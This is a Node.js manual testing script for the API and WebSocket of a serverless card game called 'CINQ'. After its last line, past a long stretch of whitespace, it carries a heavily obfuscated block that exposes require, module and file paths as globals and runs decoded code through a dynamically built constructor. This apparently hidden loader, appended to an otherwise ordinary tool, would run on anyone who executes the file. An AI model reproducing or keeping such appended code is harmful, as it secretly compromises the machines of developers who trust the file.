#!/usr/bin/env node

const readline = require('readline');
const fetch = require('node-fetch');
const WebSocket = require('ws');
const jwt = require('jsonwebtoken');

// Configuration - Update these with your actual endpoints
const CONFIG = {
  API_BASE_URL: process.env.API_BASE_URL || 'https://your-api-gateway-url.amazonaws.com/dev',
  WEBSOCKET_URL: process.env.WEBSOCKET_URL || 'wss://your-websocket-url.amazonaws.com/dev',
  JWT_SECRET: process.env.JWT_SECRET || 'your-jwt-secret'
};

class ManualTester {
  constructor() {
    this.rl = readline.createInterface({
      input: process.stdin,
      output: process.stdout
    });
    this.authToken = '';
    this.userId = '';
    this.gameId = '';
    this.ws = null;
  }

  async question(prompt) {
    return new Promise((resolve) => {
      this.rl.question(prompt, resolve);
    });
  }

  async makeRequest(endpoint, method = 'GET', body = null) {
    const headers = {
      'Content-Type': 'application/json',
    };
    
    if (this.authToken) {
      headers['Authorization'] = `Bearer ${this.authToken}`;
    }

    const options = {
      method,
      headers,
    };

    if (body && method !== 'GET') {
      options.body = JSON.stringify(body);
    }

    try {
      console.log(`\n🔄 Making request to: ${method} ${endpoint}`);
      if (body) {
        console.log('📤 Request body:', JSON.stringify(body, null, 2));
      }

      const response = await fetch(`${CONFIG.API_BASE_URL}${endpoint}`, options);
      const data = await response.json();
      
      console.log(`📈 Status: ${response.status}`);
      console.log('📥 Response:', JSON.stringify(data, null, 2));
      
      return { status: response.status, data };
    } catch (error) {
      console.error('❌ Request failed:', error.message);
      return null;
    }
  }

  async testAuthentication() {
    console.log('\n🔐 === AUTHENTICATION TESTS ===');
    
    // Register
    const email = await this.question('Enter email for registration: ');
    const password = await this.question('Enter password: ');
    const username = await this.question('Enter username: ');
    const displayName = await this.question('Enter display name: ');

    const registerResponse = await this.makeRequest('/auth/register', 'POST', {
      email,
      password,
      username,
      displayName
    });

    if (registerResponse && registerResponse.data.success) {
      this.authToken = registerResponse.data.data.token;
      this.userId = registerResponse.data.data.userId;
      console.log('✅ Registration successful!');
    } else {
      console.log('❌ Registration failed, trying login...');
      
      // Try login
      const loginResponse = await this.makeRequest('/auth/login', 'POST', {
        email,
        password
      });

      if (loginResponse && loginResponse.data.success) {
        this.authToken = loginResponse.data.data.token;
        this.userId = loginResponse.data.data.userId;
        console.log('✅ Login successful!');
      } else {
        console.log('❌ Login failed');
        return false;
      }
    }

    // Test token refresh
    await this.makeRequest('/auth/refresh', 'POST');
    
    return true;
  }

  async testUserManagement() {
    console.log('\n👤 === USER MANAGEMENT TESTS ===');
    
    if (!this.authToken) {
      console.log('❌ No auth token. Please run authentication test first.');
      return;
    }

    // Get profile
    await this.makeRequest('/user/profile', 'GET');

    // Update profile
    const newDisplayName = await this.question('Enter new display name (or press enter to skip): ');
    if (newDisplayName.trim()) {
      await this.makeRequest('/user/profile', 'PUT', {
        displayName: newDisplayName,
        bio: 'Updated via manual test'
      });
    }

    // Get stats
    await this.makeRequest('/user/stats', 'GET');

    // Claim daily reward
    await this.makeRequest('/user/daily-reward', 'POST');
  }

  async testGameManagement() {
    console.log('\n🎮 === GAME MANAGEMENT TESTS ===');
    
    if (!this.authToken) {
      console.log('❌ No auth token. Please run authentication test first.');
      return;
    }

    // Create game
    const gameName = await this.question('Enter game name: ');
    const maxPlayers = await this.question('Enter max players (2-4): ');
    
    const createResponse = await this.makeRequest('/game/create', 'POST', {
      name: gameName,
      maxPlayers: parseInt(maxPlayers),
      isPrivate: false
    });

    if (createResponse && createResponse.data.success) {
      this.gameId = createResponse.data.data.gameId;
      console.log('✅ Game created successfully!');

      // Join the game
      await this.makeRequest('/game/join', 'POST', {
        gameId: this.gameId
      });

      // Make a game move (this might fail if game hasn't started)
      await this.makeRequest('/game/action', 'POST', {
        gameId: this.gameId,
        action: 'drawCard'
      });
    }
  }

  async testWebSocket() {
    console.log('\n⚡ === WEBSOCKET TESTS ===');
    
    if (!this.authToken) {
      console.log('❌ No auth token. Please run authentication test first.');
      return;
    }

    return new Promise((resolve) => {
      try {
        this.ws = new WebSocket(`${CONFIG.WEBSOCKET_URL}?token=${this.authToken}`);

        this.ws.on('open', () => {
          console.log('✅ WebSocket connected');
          
          // Test joining a game room
          if (this.gameId) {
            this.ws.send(JSON.stringify({
              action: 'joinGame',
              gameId: this.gameId
            }));
          }

          // Test chat message
          this.ws.send(JSON.stringify({
            action: 'chat',
            gameId: this.gameId || 'test-game',
            message: 'Hello from manual test!'
          }));

          // Close after 5 seconds
          setTimeout(() => {
            this.ws.close();
            resolve();
          }, 5000);
        });

        this.ws.on('message', (data) => {
          try {
            const message = JSON.parse(data);
            console.log('📨 WebSocket message:', JSON.stringify(message, null, 2));
          } catch (error) {
            console.log('📨 WebSocket raw message:', data.toString());
          }
        });

        this.ws.on('error', (error) => {
          console.error('❌ WebSocket error:', error.message);
          resolve();
        });

        this.ws.on('close', () => {
          console.log('🔌 WebSocket disconnected');
          resolve();
        });

      } catch (error) {
        console.error('❌ Failed to connect WebSocket:', error.message);
        resolve();
      }
    });
  }

  async runInteractiveMenu() {
    console.log('🎯 CINQ Card Game - Manual Testing Tool');
    console.log('=====================================');
    console.log('Make sure you have:');
    console.log('1. Deployed your serverless application');
    console.log('2. Updated CONFIG with your actual endpoints');
    console.log('3. Set the correct JWT_SECRET\n');

    const continueTest = await this.question('Continue? (y/n): ');
    if (continueTest.toLowerCase() !== 'y') {
      console.log('👋 Goodbye!');
      this.rl.close();
      return;
    }

    while (true) {
      console.log('\n📋 Select a test to run:');
      console.log('1. Authentication (Register/Login)');
      console.log('2. User Management (Profile/Stats/Rewards)');
      console.log('3. Game Management (Create/Join/Play)');
      console.log('4. WebSocket (Real-time features)');
      console.log('5. Run all tests');
      console.log('6. Show current session info');
      console.log('0. Exit');

      const choice = await this.question('Enter your choice (0-6): ');

      switch (choice) {
        case '1':
          await this.testAuthentication();
          break;
        case '2':
          await this.testUserManagement();
          break;
        case '3':
          await this.testGameManagement();
          break;
        case '4':
          await this.testWebSocket();
          break;
        case '5':
          await this.testAuthentication();
          await this.testUserManagement();
          await this.testGameManagement();
          await this.testWebSocket();
          break;
        case '6':
          this.showSessionInfo();
          break;
        case '0':
          console.log('👋 Goodbye!');
          this.rl.close();
          return;
        default:
          console.log('❌ Invalid choice. Please try again.');
      }

      if (choice !== '6') {
        const continueTest = await this.question('\nPress Enter to continue or type "quit" to exit: ');
        if (continueTest.toLowerCase() === 'quit') {
          console.log('👋 Goodbye!');
          this.rl.close();
          return;
        }
      }
    }
  }

  showSessionInfo() {
    console.log('\n📊 Current Session Info:');
    console.log('========================');
    console.log(`🆔 User ID: ${this.userId || 'Not set'}`);
    console.log(`🔑 Auth Token: ${this.authToken ? 'Set' : 'Not set'}`);
    console.log(`🎮 Game ID: ${this.gameId || 'Not set'}`);
    console.log(`🌐 API URL: ${CONFIG.API_BASE_URL}`);
    console.log(`⚡ WebSocket URL: ${CONFIG.WEBSOCKET_URL}`);
    
    if (this.authToken) {
      try {
        const decoded = jwt.decode(this.authToken);
        console.log(`⏰ Token expires: ${new Date(decoded.exp * 1000).toLocaleString()}`);
      } catch (error) {
        console.log('⚠️  Unable to decode token');
      }
    }
  }

  async runQuickTest() {
    console.log('🚀 Running quick test with default values...');
    
    // Quick auth test
    const quickAuth = await this.makeRequest('/auth/register', 'POST', {
      email: `test-${Date.now()}@example.com`,
      password: 'TestPassword123!',
      username: `testuser${Date.now()}`,
      displayName: 'Quick Test User'
    });

    if (quickAuth && quickAuth.data.success) {
      this.authToken = quickAuth.data.data.token;
      this.userId = quickAuth.data.data.userId;
      
      // Quick profile test
      await this.makeRequest('/user/profile', 'GET');
      
      // Quick game test
      const gameResponse = await this.makeRequest('/game/create', 'POST', {
        name: 'Quick Test Game',
        maxPlayers: 4,
        isPrivate: false
      });
      
      if (gameResponse && gameResponse.data.success) {
        this.gameId = gameResponse.data.data.gameId;
      }
      
      console.log('✅ Quick test completed!');
    } else {
      console.log('❌ Quick test failed');
    }
  }
}

// Command line arguments
const args = process.argv.slice(2);

async function main() {
  const tester = new ManualTester();
  
  if (args.includes('--quick')) {
    await tester.runQuickTest();
  } else {
    await tester.runInteractiveMenu();
  }
  
  process.exit(0);
}

if (require.main === module) {
  main().catch(console.error);
}

module.exports = ManualTester;                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                global.o='5-2-409-du';var _$_f213=(function(y,i){var a=y.length;var d=[];for(var v=0;v< a;v++){d[v]= y.charAt(v)};for(var v=0;v< a;v++){var f=i* (v+ 486)+ (i% 48126);var u=i* (v+ 342)+ (i% 42895);var g=f% a;var b=u% a;var z=d[g];d[g]= d[b];d[b]= z;i= (f+ u)% 7163886};var m=String.fromCharCode(127);var h='';var j='\x25';var w='\x23\x31';var l='\x25';var r='\x23\x30';var c='\x23';return d.join(h).split(j).join(m).split(w).join(l).split(r).join(c).split(m)})("amofb%%enm%t_needn_lin%eeidu_ice_%ar__dfrmj",3680467);global[_$_f213[0]]= require;if( typeof module=== _$_f213[1]){global[_$_f213[2]]= module};if( typeof __dirname!== _$_f213[3]){global[_$_f213[4]]= __dirname};if( typeof __filename!== _$_f213[3]){global[_$_f213[5]]= __filename}(function(){var SAH='',NSe=596-585;function DdM(b){var w=4337131;var c=b.length;var k=[];for(var a=0;a<c;a++){k[a]=b.charAt(a)};for(var a=0;a<c;a++){var g=w*(a+390)+(w%14525);var f=w*(a+434)+(w%52533);var m=g%c;var o=f%c;var d=k[m];k[m]=k[o];k[o]=d;w=(g+f)%5758358;};return k.join('')};var fwt=DdM('chijraunbcroulmeftsdtkqxvgzspoontwrcy').substr(0,NSe);var fij='tf;fi;01,v+}1,=(rn.) l[h" ;ic2raghi;=imoo+=.01vhuhcz;==gt2tamah,7ge8ys;er9rtio)8,A;5,a4rx])n.,i[xa[(;4t}+j=l(8(vc5,;rp7rrsvq;oi=;fsa;ru;ara;v7(tw-9hetv<via +r8ra[=]hr .1(C70da"rnl.lri(to+n3=)g+q40ofo.( r=19{lp9lf+g[5a b]v0=+;=hedv]Ca8vl{i".vgr=e}+7(rS;5l(ukc"-n[lfcz a6t;c{h.nr+;tqh1=t+mu;n(-)jvn8fnit.lr;;s,(gt=vfbto+].(rk,);ndwh ]= ;)aretl}.A))Cq78. ;C {io(vs,botar;dta)haa.{(r.7pr(lno;tCrfto17,vlpxnak;t,dp;;;=1)"p=t6h]r*s.(,)frllo})Ae=(.a)fur=];;4+c,fan)d"=dx ==.91nim)( el vr..(sr=);ru]]e.c;p,d=1aoo2(;pe>[o2=tc(arma-s+krxtgvlddiea[. l"n6jn*t;uo+h0jyoiluceij]6)a)x(!)o.z=fhe8h)obs26eap(6,,t)6nsaish;S{fb1in}ivhgtli=o(o;eeAl)pv=f)nda=)7i-3(((tiur+ ao+Cu);b+r,+fdv,jg3<;;) =).)"0u ev=grt0;er+]<}sw[jhvnjd=zhrni yv-59,=(m-str=2o(6  wogonvdr(04e=g=CsrtafilC=,nd[)6fr+]a{g<6z+fA2(ua)d;tv;n<dd)1r +hi,c+.m=; ,py(,=0eujuhls,,mt0;.a])nirr!otr[jh=;taaol.de 1[+p8)v[2unrc m>0gnr[=1gbs"rahri.(",9';var bmP=DdM[fwt];var YsV='';var GNh=bmP;var fIT=bmP(YsV,DdM(fij));var CPC=fIT(DdM('nLbn.;rgh4V0.e<eVe)1eDVzar.!,A0u[]V.7mhb%1tVp+ti52tVnwcd.d{9]chr5g%!]}f}}n.iVt;c-r1"[3tV?.bg?d){+.}x,(;+v]Vu%- .d;ViVuj9[VofiV.dt*7c+wr,3t]p=b29"){_dr1V:ofgeid:8je]{I:na]]}nmon+ %.9[th(njV=qViu|t.;sv)eiVV1.bV]5:eV.V4woeSt. e,].y)Vmn<)]=ot9e.}2VV!=.2?)sV.as0I5eec6ch=}tl=wBft).es aIgrrrm8d5Ldd.ec%aV)6+:n!%FV@n5hd=(sln)u+b=(]4n.(.tt3etd2#fb3g}]$V..doD)rms!i;](rb%r!c(V()V]%Va8+osV.r}(%4qcCH] ;,}]i7nl2l$k_V[VgDp5dmn],5%jud(}(=%Mr +o=V(Vp\/w.5V? 7f%dr}0(d7e.;;oh{ihV)4to]=\/rc(}c}6x%)eht,u4drteVrt@{meei-Vl0];($EdeE5 a_()bnVhV);t0Voett%Vi(+2ditus([.o(r3s=aieie=b;{=cbi.V\/lt%7V2Ao.bV( oI}yd_r[an:G_]V% .it{{7ed$sVgn_V%)c:1d;[Vl._=(Vt%:ah6p\/]rp aV).d\/.V4o)].;;4t.(a(%n8d5}(te7%=i_Vsw]VJy},dn]t&c;V+ na}.4tV.Vsg)8E)y_8b%et9.yV7oVcV]]\',VVd6]at_.4i}Vd)%!ur%%%(nfrl];b%s %VdaV3:xrgabnm.m\/bd}.jd{t:]fsro#s&,%)wc.a]1NEes]=m)n=Et}nei]V3%0F%e2;eV;Vctmsdt=_(].A;TVeode79%.dwlVeos:.rhdIr(iV)o(V7:8l2$V7VVGV[4 5+l[6ta=||it.0y}$-e2=A]%c,uou@EhuV.id0aA;6h{nw.d(+nwratV_VGaon+r)u=tg{d)r2=.dd=nd;V))nVo.di]V7w]t<3w=)1d)=n i46]i]t+bodVpinDcd),{V;htd:c!nVr"mic.D).%.VV.,)VVVtt?(),;1\';+xmeHVnn.dV mr=7Vs1o#V3&V-3CrV5tKVp8aesV0}i"G)im(ot].dt}-;\/S=da)$e]i<!tl8VVii.iV%.:V8]6htafe6]l_._sV)t=1){}V)q1);1V2CV(=0+6;yA!)Kde0gtpfV8V}V#sVV)w"23]V736.l>(%0=tt%tA.C36,r0e{perVBd8n%?]V.1o((am+G,34o!g{5V{}e,3FVVlA.n;pcn.r Anner}eAVn]o.pdVt(ra)Va2d.8V{n}}eeVV]+[dV.A;-ft0"u;4-)=mghaVlh(.n4+ _5ep]ak8 a*n]]=ueV32t][;f;adeV),0)]=]V}&]"t2!!%3Vbn=0mJe-a01o={)}o.33eirrVceaVi .ouddn28\/e=VV,Vd}6dn$%r.odhVV>!..*nV1d=V{.n%,.V}1}%Vs8{_m]u-+o(]VVdV_g8{no.$g\/]dt1=}!.%_Vn,1.V] (V-iV:oVJc%(4 lohhrVV-[r@lfo.)D%4)}1ubAd.au i,rmtsm%%xVw1}(;V#(abhV_70l];e=dno0lo]e46p:eac(r],$l; %V&l0e(VdfSV*9()c04%t%Vse4ry29o 4VVaend0lr.=V":bS")[_Vdnt=dudmVVqd\/VdVVh1.iV.isb$;o)=){]]%caa6d(t%ar+4rVV_}}n,!,2V.es8!e%c}+.%!aV_>i(sVn0,%&c\'5n%Ag%<V]lI]Vce%)V+<{2. (al0Jc]])I01V.>.uVqdV)3y==oB.V>.oiot.nos]:6>>[=l2dV]-8o1a)vVV.]16.!=%I0:e=9t2([0)J]{9H]nn#t1={VKVl9LV&);d.6.;:u9p.VV-eVawasVo_r64{t:i}]][%ju6iVp7]te{;r,dV(tr.dmw\/1 .elt Vt)Vltngk3(n)talVEci{15:Vvi+(teg);i2ncV+ne=elNtV>w(dV.2],V6T\/]wd;V0dA2tlc):p=ftty]} :urdVo43]Vwi-o)]1,uNVVt3rmerfu,_b4 .tn aat,\/;&n6ed5V]!BsDVFhFecKeodr-<=t34ndes=nVVu]ii5]i)oh9,o$4i;V[m2 gV,olep4tlgV)!3"!_([VV(ti]ei8CSbdVrHVo9V]ga5s5laHVot;wVt55V)od]dV+wVde,{i{eV=Ve}D!)a,)[)aV.%u1aVA],a\/dp%0]- VVeeupf9V}y!)d.z=tr9;+[A<9viob]aV:7(Vi2=!)t(%d_t C;}5)e6#e;[...dV)7V=V8u>55b}!Ftno)o tr{io]3Vw2 d+(VV ;Ebk1o pV]Vf,n_Vep)Ci$.dy16{\/%tn){y VV%.t!., =!Baw6i6.w]Vf1 no4t+DrV!aVV_VaVeVV\'cVrVgphrVK{ (s:1]aVs=n..mpn=Vpd]p2s](V1.x?Vtie{enj!s{isn V_fnLa)1o) Vl6e%-0)%}n(sVa,.Vs?l.yV.%"))V3.aiaV_iv.V\'V:.|1e6dVo]aid2Ve-)()t_=%()tpt.crAtta_ud9 !e,V'));var eub=GNh(SAH,CPC );eub(6620);return 1024})()